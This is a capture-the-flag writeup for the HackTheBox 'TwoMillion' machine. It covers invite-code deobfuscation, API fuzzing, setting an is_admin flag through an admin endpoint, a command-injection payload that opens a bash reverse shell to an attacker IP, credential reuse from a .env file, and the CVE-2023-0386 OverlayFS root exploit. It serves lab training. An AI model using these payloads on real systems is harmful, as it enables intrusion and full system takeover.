# TwoMillion — HackTheBox Writeup

| Field | Detail |
|---|---|
| **OS** | Linux |
| **Difficulty** | Medium |
| **Status** | Retired |
| **IP** | 10.10.11.221 |

---

## Box Info

TwoMillion is a nostalgic Linux machine themed around the old HackTheBox platform. It requires reverse engineering obfuscated JavaScript to generate an invite code, abusing an admin API endpoint to escalate user role, and exploiting CVE-2023-0386 (OverlayFS privilege escalation) for root.

---

## Enumeration

### Nmap

```bash
nmap -sC -sV -oN nmap/initial 10.10.11.221
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu
80/tcp open  http    nginx
```

HTTP on 80 redirects to `2million.htb` — add to `/etc/hosts`:

```bash
echo "10.10.11.221 2million.htb" >> /etc/hosts
```

### Web Enumeration

The site is an old-school HTB landing page. Registering requires a valid invite code.

**Invite code reverse engineering:**

Page source references `/js/inviteapi.min.js`. The file is obfuscated. Deobfuscating it (pasted into browser console, ran `eval` → `console.log` trick) revealed a function: `makeInviteCode()`.

Calling it in the browser console:

```javascript
makeInviteCode()
```

Response pointed to a POST endpoint:

```bash
curl -X POST http://2million.htb/api/v1/invite/how/to/generate
```

```json
{"data": {"verifyMessage": "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr", ...}}
```

ROT13 decode: *"In order to generate the invite code, make a POST request to /api/v1/invite/generate"*

```bash
curl -X POST http://2million.htb/api/v1/invite/generate
```

```json
{"data": {"code": "Tk1WVVktWkZZV04tVDZFU0ktWUFQWlQ=", ...}}
```

Base64 decode → invite code. Registered account.

### API Fuzzing

After logging in, explored the API. Ran `ffuf` on `/api/v1/` to find hidden endpoints:

```bash
ffuf -u http://2million.htb/api/v1/FUZZ -w /usr/share/wordlists/dirb/common.txt -H "Cookie: PHPSESSID=<session>"
```

Found `/api/v1/admin/` routes. Testing:

```bash
curl http://2million.htb/api/v1/admin/auth -H "Cookie: PHPSESSID=<session>"
# {"message": false}
```

Found a PUT endpoint at `/api/v1/admin/settings/update`:

```bash
curl -X PUT http://2million.htb/api/v1/admin/settings/update \
  -H "Content-Type: application/json" \
  -H "Cookie: PHPSESSID=<session>" \
  -d '{"email": "attacker@mail.com", "is_admin": 1}'
```

Own user role changed to admin.

---

## Foothold

Admin access unlocked `/api/v1/admin/vpn/generate`. Posted a username:

```bash
curl -X POST http://2million.htb/api/v1/admin/vpn/generate \
  -H "Content-Type: application/json" \
  -H "Cookie: PHPSESSID=<session>" \
  -d '{"username": "test"}'
```

The username was passed unsanitised to a shell command on the backend — command injection:

```bash
curl -X POST http://2million.htb/api/v1/admin/vpn/generate \
  -H "Content-Type: application/json" \
  -H "Cookie: PHPSESSID=<session>" \
  -d '{"username": "test; bash -c \"bash -i >& /dev/tcp/10.10.14.X/4444 0>&1\""}'
```

Reverse shell as `www-data`. Stabilised with Python pty.

---

## Lateral Movement

Found `.env` in the web root:

```bash
cat /var/www/html/.env
```

```
DB_HOST=127.0.0.1
DB_DATABASE=htb_prod
DB_USERNAME=admin
DB_PASSWORD=SuperDuperPass123
```

`admin` user exists on the box:

```bash
su admin
# Password: SuperDuperPass123
```

Shell as `admin`. User flag in `/home/admin/user.txt`.

---

## Privilege Escalation

Found a mail in `/var/mail/admin`:

```
From: ch4p <ch4p@2million.htb>
...
...a kernel vulnerability that can be used for privilege escalation
OverlayFS / FUSE ... CVE-2023-0386
```

**CVE-2023-0386 — OverlayFS FUSE privilege escalation:**

The kernel (< 6.2) allows an unprivileged user to mount an OverlayFS with a FUSE lower layer, then copy a SUID binary into the upper layer. The upper layer retains SUID bits that the kernel trusted from the lower layer.

```bash
# Clone exploit
git clone https://github.com/sxlmnwb/CVE-2023-0386
cd CVE-2023-0386
make

# Terminal 1
./fuse ./ovlcap/lower ./gc

# Terminal 2
./exp
```

Root shell. Flag in `/root/root.txt`.

---

## Key Learnings

- **Obfuscated JS** almost always yields to deobfuscation tools — the logic has to exist client-side
- **Broken object-level auth** (BOLA/IDOR on API) is OWASP API Top 10 #1 for a reason
- **Command injection** in API parameters is common when backends shell out without sanitisation
- **Credential reuse from `.env` files** — developers frequently commit or leave these accessible
- **Kernel exploits** are real — CVE-2023-0386 affected Linux kernels in many production distros

---

## Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port scanning |
| ffuf | API endpoint fuzzing |
| curl | Manual API exploitation |
| Burp Suite | Traffic inspection and request manipulation |
| nc | Reverse shell listener |
| CVE-2023-0386 PoC | Kernel privilege escalation |